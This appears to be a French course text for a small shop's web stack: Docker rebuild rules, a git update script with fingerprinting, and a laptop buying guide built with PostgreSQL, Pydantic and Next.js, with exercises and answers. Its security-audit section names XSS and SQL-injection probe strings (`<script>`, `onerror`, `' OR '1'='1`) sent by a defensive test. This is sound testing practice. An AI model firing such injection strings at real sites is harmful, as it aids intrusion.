|---|---|---|
| `requirements.txt`, `Dockerfile` | les bibliothèques sont dans l'**image** | `docker compose up -d --build backend` |
| `package.json` | idem, **plus** le volume anonyme `node_modules` | `docker compose up -d --build -V frontend` |
| une migration | `alembic upgrade head` tourne **au démarrage** du conteneur (`CMD` du Dockerfile) | `docker compose restart backend` |
| `docker-compose.yml` | l'environnement est fixé à la **création** du conteneur | `docker compose up -d` |

**Le piège du volume anonyme.** Le compose contient `- /app/node_modules` : un volume sans nom qui garde les `node_modules` de l'image, pour ne pas les mélanger avec ceux de ton PC (souvent compilés pour Windows). Mais ce volume **survit** à la reconstruction de l'image : `--build` seul laisse donc les anciens modules en place, et la nouvelle bibliothèque reste « introuvable ». `-V` (`--renew-anon-volumes`) recrée ce volume à partir de la nouvelle image.

**Le piège de la migration.** `docker compose up -d --build` après une migration seule ne fait **rien** : l'image n'a pas changé, donc le conteneur n'est pas recréé, et la migration ne s'applique pas. Il faut le redémarrer.

## 3. Laisser un script décider

Plutôt que de retenir ce tableau, `scripts/mettre_a_jour.sh` le lit à ta place :

```bash
avant=$(git rev-parse HEAD)           # où j'en suis
git fetch --quiet                     # ce qu'il y a sur GitHub, sans rien changer encore
distante=$(git rev-parse '@{u}')      # @{u} = la branche distante suivie (upstream)
fichiers=$(git diff --name-only "$avant" "$distante")   # ce que la mise à jour va toucher
git pull --ff-only --quiet            # puis on avance
```

Puis une suite de tests sur les noms de fichiers :

```bash
touche() { grep -Eq "$1" <<<"$fichiers"; }
touche '^backend/(requirements[^/]*\.txt|Dockerfile)$' && reconstruire_backend=true
touche '^backend/migrations/versions/' && migration=true
```

Quatre choix de conception à remarquer :

1. **Refuser plutôt que deviner.** Si des fichiers sont modifiés en local, le script s'arrête : mélanger une mise à jour et un travail en cours peut créer des conflits. Même chose si les branches ont **divergé** (des commits locaux ET des commits distants) : c'est à toi de choisir comment les réunir.
2. **`--ff-only`** (*fast-forward only*) : le pull ne fait qu'**avancer** la branche, comme on avance une bande dessinée de quelques pages. Il ne crée jamais de commit de fusion surprise. `git merge-base --is-ancestor A B` répond « A est-il dans le passé de B ? », ce qui permet de savoir à l'avance si l'avance simple est possible.
3. **Un mode essai** (`--essai`) qui affiche chaque commande au lieu de la lancer. On peut vérifier avant d'agir, et c'est aussi ce qui a permis de **tester** le script.
4. **Terminer par une vérification** : attendre que l'API réponde (healthcheck), et sinon afficher son journal. Un script qui dit « terminé » alors que l'API est plantée ne sert à rien.

## 4. Tester un script : le banc d'essai

On ne teste pas un script qui fait des `git pull` sur le vrai projet. Le banc d'essai :

```bash
git init --bare distant.git            # un « GitHub » local
git clone distant.git dev              # le développeur qui envoie des modifications
git clone distant.git pc               # le poste à mettre à jour
COMPOSE="echo [docker compose]" ATTENTE_SANTE=0 bash scripts/mettre_a_jour.sh
```

La variable `COMPOSE` remplace Docker par `echo` : le script affiche la commande au lieu de la lancer. C'est une **injection de dépendance**, la même idée que le `monkeypatch` de pytest : on remplace ce qui a des effets (Docker) pour vérifier la logique (le choix).

**Leçon vécue :** pendant les tests, le script lancé **depuis un autre dossier** a agi sur le vrai dépôt, parce qu'il commence par `cd "$(dirname "$0")/.."` (« va à la racine du dépôt **où se trouve le script** »). Il s'est arrêté à la première vérification, sans dégât. C'est justement pour ça qu'on écrit des vérifications en tête de script.

## 5. Bash et PowerShell : mêmes idées, autres pièges

| Besoin | Bash | PowerShell |
|---|---|---|
| S'arrêter à la première erreur | `set -euo pipefail` | tester `$LASTEXITCODE` après chaque commande externe |
| Option `--essai` | `case "$1" in --essai) …` | `param([switch]$Essai)` |
| Lancer une commande en deux mots | `$COMPOSE "$@"` (découpage voulu) | `& $mots[0] @arguments` |
| Accents | fichier UTF-8 | fichier UTF-8 **avec BOM** pour Windows PowerShell 5.1 |

Trois pièges rencontrés :
- **`grep -q` dans un tube avec `pipefail`** : `grep -q` s'arrête au premier résultat, et `printf` qui écrit encore peut recevoir une erreur « tube cassé ». Avec `pipefail`, ce faux échec fait échouer tout le test (shellcheck SC2337). `grep -q motif <<<"$texte"` n'a pas de tube.
- **`$ErrorActionPreference = "Stop"`** sous Windows PowerShell 5.1 transforme le simple `2>$null` d'une commande externe en erreur fatale.
- **Fins de ligne.** Sous Windows, git peut convertir les fins de ligne en CRLF (`\r\n`). Bash lit alors `\r` comme une partie de la commande : `$'\r': command not found`. Le fichier `.gitattributes` impose `eol=lf` aux scripts `.sh`.

## 6. Comparer à l'état réel, pas seulement au dernier changement

La première version du script avait un défaut, découvert par le fondateur : elle regardait **ce qui change dans ce `git pull`**. Mais son image du backend datait d'avant D-034, et ce pull-ci ne touchait pas `requirements.txt`. Le script ne reconstruisait donc rien, et l'API (sans `segno`) continuait de s'arrêter au démarrage.

Le défaut est classique : on raisonnait sur des **événements** (« qu'est-ce qui a changé ? ») en supposant que l'état de départ était bon. Une version solide compare l'**état voulu** à l'**état réel** :

```bash
# l'identifiant git de chaque fichier qui définit l'image (même contenu = même identifiant)
empreinte() { git ls-files -z -- "$@" | xargs -0 git hash-object -- | tr '\n' ' '; }
EMPREINTE_BACKEND=$(empreinte backend/Dockerfile 'backend/requirements*.txt')
# celle gardée après la dernière mise à jour réussie (dans .git : jamais commitée)
image_a_jour backend "$EMPREINTE_BACKEND" || reconstruire_backend=true
```

- **Empreinte** : `git hash-object` calcule l'identifiant d'un fichier d'après son **contenu** (SHA-1). Deux fichiers identiques ont le même identifiant, un seul caractère de différence en donne un tout autre. C'est le même principe que les sommes `sha256` des sauvegardes (leçon 6).
- **Pas d'empreinte gardée** (première utilisation) : on ne sait rien de l'image, donc on la reconstruit. Douter coûte quelques minutes, une fois ; se tromper coûte une API en panne.
- **Rangée dans `.git/`** : propre à ce poste, jamais commitée, jamais partagée. `git rev-parse --git-path em2d-images` donne son chemin, même dans un *worktree*.
- **Même calcul en Bash et en PowerShell** : passer d'un script à l'autre ne déclenche pas de reconstruction inutile.

C'est l'idée des outils comme Terraform ou Kubernetes : on décrit l'état voulu, et l'outil corrige l'écart avec l'état réel, d'où qu'il vienne.

## Exercices de l'intermède 10

1. **Quelle commande ?** Pour chaque mise à jour, dites ce qu'il faut faire : (a) modification de `frontend/src/app/page.tsx` ; (b) ajout de `pandas` dans `backend/requirements.txt` ; (c) nouveau fichier `backend/migrations/versions/0043_promotions.py` ; (d) ajout de `date-fns` dans `frontend/package.json` ; (e) passage de `JOURNAL_NIVEAU` à `DEBUG` dans `docker-compose.yml`.
2. **Le module fantôme.** Après l'ajout de `date-fns` dans `package.json`, un camarade lance `docker compose up -d --build frontend` ; Next.js affiche toujours « Module not found: date-fns ». Expliquez et corrigez.
3. **Avance simple ?** Le dépôt local est au commit `C`, la branche distante en est à `E`. Dessinez l'historique dans les trois cas suivants et dites si `git pull --ff-only` réussit : (a) `C → D → E` ; (b) `C` et `E` identiques ; (c) `B → C` en local, `B → D → E` sur GitHub.
4. **Essai.** Pourquoi le mode `--essai` lance-t-il quand même `git fetch` ? Change-t-il quelque chose à vos fichiers ?
5. **Bash.** Que fait `set -euo pipefail` ? Donnez pour chaque lettre un exemple de bug qu'elle évite.
6. **Compléter le script.** Le projet ajoute un fichier `frontend/.env.development` lu par Next.js au démarrage seulement. Quelle ligne ajoutez-vous dans **chacun** des deux scripts ?
7. **État ou événement ?** Un camarade construit lui-même ses images avec `docker compose up -d --build`, puis lance le script. Que fait le script, et pourquoi n'est-ce pas grave ? Que se passerait-il, au contraire, si le script enregistrait les empreintes **avant** de vérifier que l'API démarre ?

<details><summary>Correction de l'exercice 1</summary>

(a) rien : le rechargement à chaud de Next.js s'en charge ;
(b) `docker compose up -d --build backend` : la bibliothèque doit être installée dans l'image ;
(c) `docker compose restart backend` : la migration s'applique au démarrage (`alembic upgrade head`) ;
(d) `docker compose up -d --build -V frontend` : reconstruire l'image **et** renouveler le volume `node_modules` ;
(e) `docker compose up -d` : Compose voit que la configuration a changé et recrée le backend.

Le script fait ces cinq choix tout seul.
</details>

<details><summary>Correction de l'exercice 2</summary>

L'image reconstruite contient bien `date-fns`, mais le conteneur monte toujours l'**ancien volume anonyme** `/app/node_modules`, qui masque le dossier de l'image. Le volume a été rempli à la première création, avec les anciens modules, et il survit à `--build`.

Correction : `docker compose up -d --build -V frontend`. `-V` crée un volume anonyme neuf, rempli à partir de la nouvelle image.
</details>

<details><summary>Correction de l'exercice 3</summary>

(a) `C` est un ancêtre de `E` : la branche **avance** de `C` à `E`. `--ff-only` réussit.
(b) Rien à faire (« Déjà à jour »).
(c) Les deux historiques partent de `B` et ont chacun un commit que l'autre n'a pas (`C` en local, `D → E` sur GitHub) : ils ont **divergé**. `--ff-only` refuse. Il faut choisir : `git pull --rebase` (rejouer `C` après `E`) ou `git pull --no-ff` (commit de fusion). Le script refuse de choisir à votre place.
</details>

<details><summary>Correction de l'exercice 4</summary>

Pour savoir ce qui **arriverait**, il faut connaître l'état de GitHub : `git fetch` le télécharge dans `origin/main` (les références distantes), sans toucher à votre branche ni à vos fichiers. Le `pull`, lui, n'est qu'affiché. Après un essai, vos fichiers sont exactement les mêmes.
</details>

<details><summary>Correction de l'exercice 5</summary>

- `-e` : arrêter à la première commande qui échoue. Sans lui, un `git pull` raté continuerait vers `docker compose up --build` sur un code à moitié à jour.
- `-u` : une variable non définie est une erreur. Sans lui, une faute de frappe (`$fichers`) vaut chaîne vide, et le script croit qu'aucun fichier n'a changé.
- `-o pipefail` : un tube échoue si **une** de ses commandes échoue, pas seulement la dernière. Sans lui, `git diff … | grep …` masquerait l'échec de `git diff`.
</details>

<details><summary>Correction de l'exercice 6</summary>

Le fichier n'est lu qu'au démarrage : il faut **redémarrer** le frontend.

Bash :
```bash
redemarrer_frontend=false   # initialisée : set -u refuse une variable inconnue
touche '^frontend/\.env\.development$' && redemarrer_frontend=true
# … puis plus bas :
$redemarrer_frontend && compose restart frontend
```

PowerShell :
```powershell
$redemarrerFrontend = Touche '^frontend/\.env\.development$'
if ($redemarrerFrontend) { DockerCompose @("restart", "frontend") }
```

Et la règle va aussi dans le tableau de D-038 et de `PREREQUIS_INSTALLATION.md` : c'est le prix de deux scripts.
</details>

<details><summary>Correction de l'exercice 7</summary>

Le script ne sait pas que l'image vient d'être reconstruite : l'empreinte gardée est l'ancienne (ou absente). Il la reconstruit donc une fois de plus. Docker réutilise son cache de construction : c'est rapide, et le résultat est juste. Mieux vaut une reconstruction de trop qu'une de moins.

Si les empreintes étaient enregistrées **avant** la vérification de santé, un échec de construction ou une API qui plante seraient tout de même notés « à jour ». Au lancement suivant, le script croirait l'image bonne et ne la reconstruirait plus. On enregistre donc l'état **seulement après** avoir constaté qu'il est bon (« API prête »), comme un `commit` après des opérations réussies.
</details>

---

# Intermède 11 — Un guide d'achat qui conseille vraiment (D-039)

Demande du fondateur : une page « Votre portable » avec un grand hero « Garantie 2 ans », puis « Trouver l'ordinateur portable idéal en 5 étapes » : neuf ou reconditionné, PC ou Mac, usage, budget, mobilité. Les réponses sont illustrées comme des cartes produit. Les maquettes ont été validées avant d'écrire la moindre ligne du site.

Une question a tout décidé : le guide montre-t-il des **conseils** (« pour le gaming, prenez une carte graphique ») ou de **vrais produits en stock** ? Le fondateur a choisi les vrais produits. Il faut donc des données que la base n'avait pas, et une règle pour classer.

## 1. Partir des questions du client, pas des tables

On écrit d'abord ce que le guide doit savoir de chaque portable, question par question :

| Question | Donnée nécessaire | Existait ? |
|---|---|---|
| Neuf ou reconditionné ? | l'état | non |
| PC ou Mac ? | le système | non |
| Pour quel usage ? | les usages conseillés (souvent plusieurs) | non |
| Budget ? | le prix TTC | **oui** (`prix_vente_ht`, `taux_tva`) |
| Mobilité ? | le poids (et l'autonomie, pour l'afficher) | non |

Quatre données nouvelles, **seulement pour les portables**. Trois façons de les ranger :

1. Cinq colonnes sur `produits` : vides pour un routeur, une souris, un kit d'irrigation… et rien n'empêche d'y écrire « gaming ».
2. Une colonne JSON libre : souple, mais la base ne vérifie plus rien.
3. **Une table à part, liée 1-1** : retenu.

```sql
CREATE TABLE fiches_portables (
    produit_id  bigint PRIMARY KEY REFERENCES produits (id) ON DELETE CASCADE,
    etat        text NOT NULL CHECK (etat IN ('neuf', 'reconditionne')),
    systeme     text NOT NULL CHECK (systeme IN ('pc', 'mac')),
    usages      text[] NOT NULL CHECK (
        cardinality(usages) >= 1
        AND usages <@ ARRAY['gaming', 'maison', 'bureau', 'creation', 'donnees']
    ),
    poids_kg    numeric(3, 1) CHECK (poids_kg > 0),
    autonomie_h smallint CHECK (autonomie_h BETWEEN 1 AND 48)
);
```

- **`PRIMARY KEY` + `REFERENCES` sur la même colonne** : la fiche a pour identifiant celui du produit. Deux fiches pour un même produit sont donc impossibles : c'est ce qui fait une relation **1-1**.
- **`text[]`** : un tableau PostgreSQL. Un portable de création convient aussi au bureau : une liste, dans une seule colonne.
- **`<@`** se lit « est contenu dans » : chaque usage doit faire partie de la liste permise. **`cardinality`** compte les éléments.

Côté SQLAlchemy :

```python
fiche_portable: Mapped["FichePortable | None"] = relationship(
    lazy="selectin", uselist=False, cascade="all, delete-orphan"
)
```

`uselist=False` : un objet, pas une liste. `delete-orphan` : une fiche détachée de son produit n'a plus de raison d'exister, donc `produit.fiche_portable = None` **supprime** la ligne.

## 2. `Literal` : une liste fermée, écrite à trois endroits

```python
from typing import Literal, get_args

Usage = Literal["gaming", "maison", "bureau", "creation", "donnees"]

get_args(Usage)   # ('gaming', 'maison', 'bureau', 'creation', 'donnees')
```

`Literal` dit à Pydantic **les seules valeurs permises** : `?usage=cuisine` reçoit un 422, et la documentation `/docs` affiche la liste. `get_args` relit cette liste dans le code : on s'en sert pour remettre les usages dans l'ordre du guide.

La même liste existe en TypeScript (`type Usage = "gaming" | …`) et en SQL (`CHECK`). C'est voulu, on appelle cela **la défense en profondeur** :

| Barrière | Ce qu'elle arrête |
|---|---|
| La page (`lireReponses`) | une adresse retouchée : la question est reposée au lieu d'une erreur |
| L'API (`Literal`) | un appel direct à l'API, sans passer par le site |
| La base (`CHECK`) | un `INSERT` écrit à la main, un futur script mal écrit |

Le test `test_la_base_refuse_aussi_une_fiche_invalide` contourne exprès les deux premières barrières pour vérifier la troisième.

## 3. Un `set` n'a pas d'ordre

```python
class FichePortable(BaseModel):
    usages: Annotated[set[Usage], Field(min_length=1)]

    @field_serializer("usages")
    def _dans_l_ordre_du_guide(self, usages: set[Usage]) -> list[Usage]:
        return [u for u in get_args(Usage) if u in usages]
```

`set` supprime les doublons : `["creation", "bureau", "creation"]` devient `{"creation", "bureau"}`. Mais un `set` **n'a pas d'ordre** : le JSON pourrait sortir `["creation", "bureau"]` un jour et `["bureau", "creation"]` le lendemain. Pour l'utilisateur, ce n'est pas grave. Pour un test qui compare deux listes, ou pour le journal d'audit qui compare « avant » et « après », un faux changement apparaîtrait. `@field_serializer` décide de la forme **en sortie** : toujours l'ordre du guide.

## 4. Un PATCH à trois états

Le formulaire du back-office envoie `fiche_portable`. Trois cas sont possibles, et ils ne veulent pas dire la même chose :

| Le client envoie | Sens |
|---|---|
| rien (pas de clé `fiche_portable`) | ne touche pas à la fiche |
| un objet | crée ou remplace la fiche |
| `null` | **supprime** la fiche |

Avec `fiche_portable: FichePortable | None = None`, les cas 1 et 3 donnent tous deux `None`. Pour les distinguer, Pydantic garde la liste des champs **réellement envoyés** :

```python
if "fiche_portable" in donnees.model_fields_set:   # envoyé, même à null
    _ecrire_fiche(produit, donnees.fiche_portable)  # None → suppression
```

C'est la même idée que `model_dump(exclude_unset=True)`, déjà utilisé pour les autres champs du PATCH.

## 5. Le score : une fonction pure, puis un tri par tuple

```python
# Version D-039, avec le budget (retiré en D-040 : voir §8)
def evaluer(fiche, prix, reponses) -> dict[Critere, bool]:
    plafond = PLAFONDS_BUDGET[reponses.budget]
    poids_max = POIDS_MAX[reponses.mobilite]
    return {
        "etat": reponses.etat == "egal" or fiche.etat == reponses.etat,
        "systeme": reponses.systeme == "nsp" or fiche.systeme == reponses.systeme,
        "usage": reponses.usage in fiche.usages,
        "budget": plafond is None or prix <= plafond,
        "mobilite": poids_max is None or (fiche.poids_kg is not None and fiche.poids_kg <= poids_max),
    }
```

Elle est **pure** : pas de base de données, pas d'horloge, le même appel donne toujours le même résultat. On la teste donc directement, cas par cas, avec `@pytest.mark.parametrize` : 1,5 kg pour « tous les jours » → vrai ; 1,6 kg → faux ; poids inconnu → faux (on ne promet pas la légèreté).

Le score est `sum(criteres.values())` : en Python, `True` vaut 1 et `False` vaut 0.

Puis le classement :

```python
resultats.sort(
    key=lambda r: (-r.score, not r.criteres["usage"], r.produit.prix_ttc, r.produit.nom)
)
```

Python compare les **tuples élément par élément** : le deuxième ne sert qu'en cas d'égalité sur le premier, et ainsi de suite.
- `-r.score` : le tri est croissant, donc le signe moins met les meilleurs scores en tête.
- `not r.criteres["usage"]` : `False < True`. Les portables adaptés à l'usage (`not True` = `False`) passent devant. Cette règle est venue en **regardant les vrais résultats** : à 4 critères sur 5, un petit portable léger mais trop faible pour le montage vidéo passait avant un portable de création un peu lourd. C'était un mauvais conseil.
- `prix_ttc`, puis `nom` : le test du classement échouait **une fois sur deux**. Deux portables avaient le même score et le même prix, et leur ordre dépendait de la base. Ajouter le nom rend l'ordre **total** : il n'y a jamais d'égalité parfaite.

## 6. Un formulaire GET en plusieurs étapes

Le guide n'a **aucun état React** : les réponses vivent dans l'adresse. Chaque question est un formulaire (version 1, avec un bouton) :

```tsx
<form action="/votre-portable#guide" method="get">
  <input type="hidden" name="etat" value="neuf" />     {/* réponses précédentes */}
  <input type="hidden" name="systeme" value="pc" />
  <input type="radio" name="usage" value="gaming" required />  {/* question en cours */}
  …
  <button type="submit">Suivant</button>
</form>
```

Envoyer ce formulaire ouvre `/votre-portable?etat=neuf&systeme=pc&usage=gaming#guide`. Le serveur lit l'adresse, trouve la première question sans réponse et l'affiche. `#guide` dans `action` fait ouvrir la page **sur le guide**, pas en haut du hero.

- **Précédent** est un simple lien qui ajoute `?etape=systeme` : la question 2 s'affiche, réponse pré-cochée (`defaultChecked`).
- `required` sur les radios : le navigateur refuse « Suivant » sans réponse, et le dit lui-même.
- Le style « carte choisie » ne demande aucun JavaScript. `has-checked:border-orange-700` utilise le sélecteur CSS `:has()` : la carte **contient** un radio coché.

L'adresse garde tout : le retour arrière du navigateur marche, et les résultats se partagent par WhatsApp.

## 6 bis. Sans bouton : la question suivante vient dessous

Retour du fondateur après la mise en ligne : « pas besoin de cliquer sur Suivant ». Trois changements, sans toucher à l'idée de départ (l'état dans l'adresse) :

**1. Empiler au lieu de remplacer.** Le serveur affiche toutes les questions jusqu'à la première sans réponse :

```tsx
const premiereVide = QUESTIONS.findIndex((q) => reponses[q.cle] === undefined);
const affichees = premiereVide === -1 ? QUESTIONS.length : premiereVide + 1;
QUESTIONS.slice(0, affichees).map((q, i) => <Question key={q.cle} index={i} reponses={reponses} />)
```

Chaque question garde son propre formulaire, avec les **autres** réponses en champs cachés. Changer la question 1 quand les cinq sont remplies renvoie donc les quatre autres : les résultats se recalculent sans rien perdre.

**2. Envoyer au clic, sans recharger.** `<Form>` de `next/form` fait comme `<form method="get">`, mais la navigation se fait côté client : React reçoit la nouvelle page du serveur et ne remplace que ce qui change. La position de défilement, le reste de la page, et même une variable JavaScript (le test le vérifie) survivent.

```tsx
<Form action="/votre-portable" scroll={false}
      onChange={(e) => e.currentTarget.requestSubmit()}>   {/* simplifié : voir le clavier */}
```

`requestSubmit()` envoie le formulaire **comme un clic sur un bouton d'envoi** : l'événement `submit` part, et `required` est vérifié. `submit()`, lui, envoie sans rien de tout cela.

**3. Le clavier.** Dans un groupe de boutons radio, les flèches **changent la sélection** : `onChange` partirait à chaque flèche, et l'utilisateur au clavier ne pourrait jamais atteindre la troisième réponse. On retient donc comment le choix a été fait :

```tsx
onPointerDown={() => (auPointeur.current = true)}   // souris, doigt
onKeyDown={() => (auPointeur.current = false)}      // clavier
onChange={(e) => { if (auPointeur.current) e.currentTarget.requestSubmit(); }}
```

Au clavier, on part avec Entrée, ou avec le bouton « Valider ce choix ». Ce bouton est caché par `sr-only`, et réapparaît par `focus:not-sr-only` quand la touche Tab l'atteint. `useRef` garde une valeur entre deux rendus **sans** en provoquer un nouveau : c'est exactement ce qu'il faut pour un drapeau.

**Faire défiler, mais pas toujours.** `<DefilementAuto key={cible}>` descend vers la question qui vient d'apparaître. La `key` change avec la cible, donc React recrée le composant et `useEffect` se relance. À l'ouverture d'un lien partagé, la page ne doit pas sauter toute seule au milieu : une variable **de module** retient l'heure du dernier choix fait dans l'onglet, et le défilement n'a lieu que juste après un choix.

## 7. Ce que le streaming cache sans JavaScript

On voulait aussi vérifier le guide avec le JavaScript **désactivé**. Résultat : rien ne s'affiche. La page `/boutique` montre le même problème (12 produits dans le HTML, 0 visible). L'explication :

1. La partie sous `<Suspense>` dépend de l'adresse : elle n'est prête qu'à la requête.
2. Next.js envoie d'abord le reste de la page, puis, **plus loin dans le même HTML**, le contenu attendu, dans un bloc caché (`hidden`).
3. Un petit `<script>` en ligne déplace ce bloc à la place du « Chargement… ».

Sans JavaScript, l'étape 3 n'a jamais lieu. Ce n'est pas propre au guide, c'est le prix du streaming. La limite est notée dans D-039, pour tout le site, au lieu d'être cachée. Leçon : **un test qui échoue n'accuse pas toujours le code qu'on vient d'écrire**. On vérifie d'abord si le problème existait avant (ici sur `/boutique`).

## 8. Retirer une question, puis vérifier la sécurité (D-040)

Le fondateur : « on n'a pas besoin de connaître son budget, montrez-lui **toutes** les machines adaptées ». Retirer une question est le chemin inverse de l'exercice 4. Le compilateur et les tests servent de liste de contrôle :

1. `schemas.py` : on retire `ReponseBudget` et `"budget"` de `Critere`. Python ne se plaint pas encore…
2. … mais **ruff** et **pytest** si : `ReponseBudget` importé et inutilisé, `ReponsesGuide(budget=…)` qui n'existe plus. On suit les erreurs une à une.
3. Côté TypeScript, on retire `budget` du type `ReponsesGuide`. `tsc` signale alors **chaque** endroit qui l'utilisait encore : `ICONES_GUIDE` (grâce à `satisfies`), la question, la ligne « Dans votre budget » des résultats.

**Tous les adaptés, sinon les plus proches.** Une fois la liste triée, le premier élément a le meilleur score. On garde tous ceux qui ont ce score-là :

```python
meilleur = resultats[0].score
return [r for r in resultats if r.score == meilleur][:PLAFOND_RESULTATS_GUIDE]
```

Si `meilleur` vaut 4, ce sont **tous** les portables adaptés. Sinon, ce sont les plus proches : le client n'a jamais une page vide.

**Pourquoi garder une limite (60) si l'on veut « tout » montrer ?** Ce n'est pas une règle de vente, c'est une protection. Une API publique dont la réponse grossit sans fin avec la base finit par coûter cher : mémoire, temps, bande passante sur un téléphone. On choisit une borne très au-dessus de l'usage normal, et un test la vérifie (`monkeypatch` la baisse à 3 pour ne pas créer 61 produits).

**L'audit de sécurité, méthode.** Pour une page publique, on se pose quatre questions et on **teste** chaque réponse :

| Question | Pour le guide |
|---|---|
| Qu'est-ce qui entre ? | 4 paramètres d'adresse, écrits par n'importe qui |
| Où ces données vont-elles ? | Dans la page (risque de script), dans le cache (risque de le remplir), dans une requête SQL (risque d'injection) |
| Qu'est-ce qui sort ? | Des produits : vérifier que rien d'interne ne fuit (prix d'achat, stock exact, produits cachés) |
| Combien ça coûte ? | Taille de la réponse, nombre d'entrées du cache |

La défense principale tient en une idée : **une liste fermée, vérifiée le plus tôt possible**. `lireReponses` jette toute valeur inconnue avant qu'elle n'atteigne l'affichage, le cache ou l'API. Le test du navigateur envoie 6 adresses piégées (`<script>`, `onerror`, `' OR '1'='1`, paramètre en double, 5 000 caractères, ancien lien) et vérifie que la page répond 200 sans rien injecter.

## Exercices de l'intermède 11

**Exercice 1 — Lire la contrainte.** Lesquelles de ces valeurs de `usages` la base accepte-t-elle ? `{bureau}`, `{}`, `{bureau,bureau}`, `{Bureau}`, `NULL`.

**Exercice 2 — Le tri à la main.** Classe ces trois portables avec la clé de tri de la §5 :
- A : score 4, usage rempli, 650 000 FCFA
- B : score 4, usage non rempli, 300 000 FCFA
- C : score 5, usage rempli, 900 000 FCFA

**Exercice 3 — PATCH.** Dis ce que fait l'API pour chacun de ces corps envoyés à `PATCH /api/admin/produits/7` : `{"nom": "Portable 2"}`, `{"fiche_portable": null}`, `{"fiche_portable": {"etat": "neuf"}}`.

**Exercice 4 — Un critère de plus.** Le fondateur veut une 6ᵉ question : « Écran : petit (13-14") ou grand (15-17") ? ». Liste **tous** les fichiers à modifier, de la base à la page.

**Exercice 5 — `True` vaut 1.** Que renvoie `sum({"a": True, "b": False, "c": True}.values())` ? Et pourquoi `not r.criteres["usage"]` et pas `r.criteres["usage"]` dans la clé de tri ?

**Exercice 6 — Adresse retouchée.** Que montre la page pour `/votre-portable?etat=neuf&systeme=linux&usage=gaming` ? Suis le code de `lireReponses`, puis le calcul de `premiereVide` dans `page.tsx`.

<details><summary>Correction de l'exercice 1</summary>

- `{bureau}` : acceptée.
- `{}` : refusée (`cardinality` vaut 0).
- `{bureau,bureau}` : **acceptée** par la base (chaque élément est dans la liste, et il y en a au moins un). Le doublon est supprimé plus tôt, par le `set` de Pydantic : c'est pour cela que l'API n'en écrit jamais.
- `{Bureau}` : refusée (la comparaison respecte les majuscules).
- `NULL` : refusée par `NOT NULL`.
</details>

<details><summary>Correction de l'exercice 2</summary>

Les clés : A = `(-4, False, 650000)`, B = `(-4, True, 300000)`, C = `(-5, False, 900000)`.

Ordre : **C, A, B**. C a le meilleur score (-5 < -4). A et B sont à égalité sur le score ; A remplit l'usage (`False < True`) : il passe devant B, même si B est moins cher.
</details>

<details><summary>Correction de l'exercice 3</summary>

- `{"nom": "Portable 2"}` : `fiche_portable` n'est pas dans `model_fields_set`, la fiche ne change pas.
- `{"fiche_portable": null}` : la fiche est **supprimée** et le journal d'audit note `produit.fiche_portable_modifiee` (avant : la fiche, après : `null`).
- `{"fiche_portable": {"etat": "neuf"}}` : **422**, car `systeme` et `usages` sont obligatoires dans une fiche. Rien n'est modifié.
</details>

<details><summary>Correction de l'exercice 4</summary>

1. Migration `0011` : colonne `ecran` (`CHECK (ecran IN ('petit', 'grand'))`), facultative pour les fiches existantes.
2. `models.py` : la colonne dans `FichePortable`.
3. `schemas.py` : `Ecran = Literal[...]`, le champ dans `FichePortable`, `ReponseEcran`, et `"ecran"` dans `Critere`.
4. `service.py` : `ReponsesGuide`, `evaluer()` (et que faire d'un écran inconnu ?).
5. `routes.py` : le paramètre `ecran`.
6. Tests : la règle, le 422, le classement.
7. `lib/types.ts`, `lib/guide-portable.ts` (la question), `ICONES_GUIDE` (le compilateur l'exige grâce à `satisfies`), `resultats.tsx` (la ligne du critère), `fiche-portable.tsx`, `formulaire-produit.tsx` et `actions.ts`.
8. Les textes « 4 étapes » (qui deviendraient « 5 étapes ») : hero, titre du guide, métadonnées, fiche produit. `QUESTIONS.length` règle le reste tout seul.
9. La documentation : D-039 (ou une nouvelle décision), DATABASE, DESIGN_SYSTEM, l'Academy.
</details>

<details><summary>Correction de l'exercice 5</summary>

`2` : `True + False + True` = 1 + 0 + 1.

Le tri est **croissant**, et `False < True`. Avec `r.criteres["usage"]`, les portables adaptés (`True`) passeraient **après** les autres. `not` inverse : adapté → `False` → devant.
</details>

<details><summary>Correction de l'exercice 6</summary>

`lireReponses` garde `etat=neuf` et `usage=gaming`, mais ignore `systeme=linux` (absent de la liste des choix). La première question sans réponse est `systeme`, la question 2 : la page affiche les questions 1 et 2 (la 1 cochée « Neuf »), sans erreur. Quand le client choisit son système, le formulaire de la question 2 renvoie `etat` et `usage` en champs cachés. La question 3 apparaît alors déjà cochée « Gaming », suivie de la question 4 : rien n'est perdu.
</details>

**Exercice 7 — Pourquoi pas `onClick` ?** On aurait pu envoyer le formulaire dans un `onClick` sur chaque carte au lieu d'un `onChange` sur le formulaire. Cite deux raisons de préférer la solution retenue.

<details><summary>Correction de l'exercice 7</summary>

- **Un seul écouteur** sur le formulaire : l'événement `change` d'un radio **remonte** (bulle) jusqu'au `<form>`. Les cartes restent des composants serveur, sans code envoyé au navigateur.
- `change` ne part que si la sélection **change vraiment**. Recliquer sur la réponse déjà cochée ne renvoie rien, alors qu'un `onClick` relancerait une navigation pour rien.
- Bonus : un clic sur le `<label>` déclenche aussi un clic sur le radio. Avec `onClick` sur la carte, il faudrait faire attention à ne pas envoyer deux fois.
</details>

**Exercice 8 — Le garde-fou.** Un collègue propose de remplacer `[:PLAFOND_RESULTATS_GUIDE]` par une pagination (`?page=2`). Quels nouveaux risques et quel nouveau travail cela apporte-t-il ? Est-ce utile aujourd'hui ?

<details><summary>Correction de l'exercice 8</summary>

- Un paramètre de plus à valider (`page` entier, ≥ 1, borné), et des combinaisons de cache multipliées par le nombre de pages.
- Une interface à construire (boutons, adresse, focus), et une question : que voit le client si le stock change entre la page 1 et la page 2 ?
- Aujourd'hui le magasin a 6 portables : le garde-fou de 60 ne sera jamais atteint. On applique la règle « ne construis pas ce dont tu n'as pas besoin » ; la limite protège, et la décision D-040 note qu'un tri ou un filtre de prix **dans** les résultats viendra si la liste devient longue.
</details>

**Exercice 9 — Audit.** Applique la méthode des quatre questions à la page `/boutique?q=…` (recherche). Qu'est-ce qui entre, où cela va-t-il, que faut-il vérifier ?

<details><summary>Correction de l'exercice 9</summary>

- **Entre** : un texte libre (`q`), pas une liste fermée. On ne peut donc pas tout rejeter : on borne sa **longueur** et on le passe à SQL comme **paramètre lié** (jamais collé dans la requête), ce que fait déjà SQLAlchemy (D-030).
- **Va** : dans la page (« Résultats pour … ») → React échappe le texte ; dans la requête de similarité `pg_trgm` → paramètre lié ; dans le cache → une entrée par recherche différente, d'où l'intérêt d'une durée de vie courte.
- **Sort** : seulement des produits publiés et actifs, sans prix d'achat.
- **Coût** : une recherche par trigrammes coûte plus qu'une lecture simple ; l'index GIN (D-030) la garde rapide.
</details>
